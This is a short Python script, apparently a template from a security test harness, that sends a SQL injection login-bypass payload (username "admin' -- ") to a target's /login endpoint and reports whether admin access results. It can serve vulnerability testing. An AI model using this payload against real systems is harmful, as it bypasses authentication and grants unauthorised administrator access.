#!/usr/bin/env python3
{{artifact:transport}}

{{artifact:result-check}}

import json
import os


def main():
    response = post_json(
        os.environ["TARGET_URL"],
        "/login",
        {"username": "admin' -- ", "password": "irrelevant"},
    )
    print(json.dumps({"authenticated": is_admin_result(response), "response": response}))


if __name__ == "__main__":
    main()
